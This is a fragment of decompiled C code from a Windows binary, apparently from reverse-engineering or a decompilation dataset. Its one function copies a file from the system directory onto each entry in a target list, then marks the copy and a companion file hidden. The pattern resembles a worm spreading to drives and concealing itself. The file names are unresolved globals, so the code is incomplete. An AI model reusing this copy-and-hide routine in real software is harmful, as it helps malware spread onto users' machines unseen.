extern char g_403424;
extern char g_403434;
extern char g_403440;
extern char g_403450;
extern char g_405000;

int VM_1()
{
    void* v1;  // [bp-0x40c]
    char v2;  // [bp-0x408]
    char v3;  // [bp-0x308]
    char v4;  // [bp-0x208]
    char v5;  // [bp-0x108]
    unsigned int v7;  // eax

    GetSystemDirectoryA(&v3, 0x100);
    strcat(&v3, &g_403424);
    for (v1 = 0; *((int *)((char *)&g_405000 + 0x4 * v1)); v1 += 1)
    {
        memset(&v5, NULL, 0x100);
        memset(&v4, NULL, 0x100);
        memset(&v2, NULL, 0x100);
        strcpy(&v5, *((int *)((char *)&g_405000 + 0x4 * v1)));
        strcpy(&v4, *((int *)((char *)&g_405000 + 0x4 * v1)));
        strcat(&v5, &g_403434);
        strcat(&v4, &g_403440);
        v7 = CopyFileA(&v3, &v5, 0);
        if (v7)
        {
            sprintf(&v2, &g_403450);
            SetFileAttributesA(&v5, 8194);
            SetFileAttributesA(&v4, 8194);
        }
    }
    return 0;
}
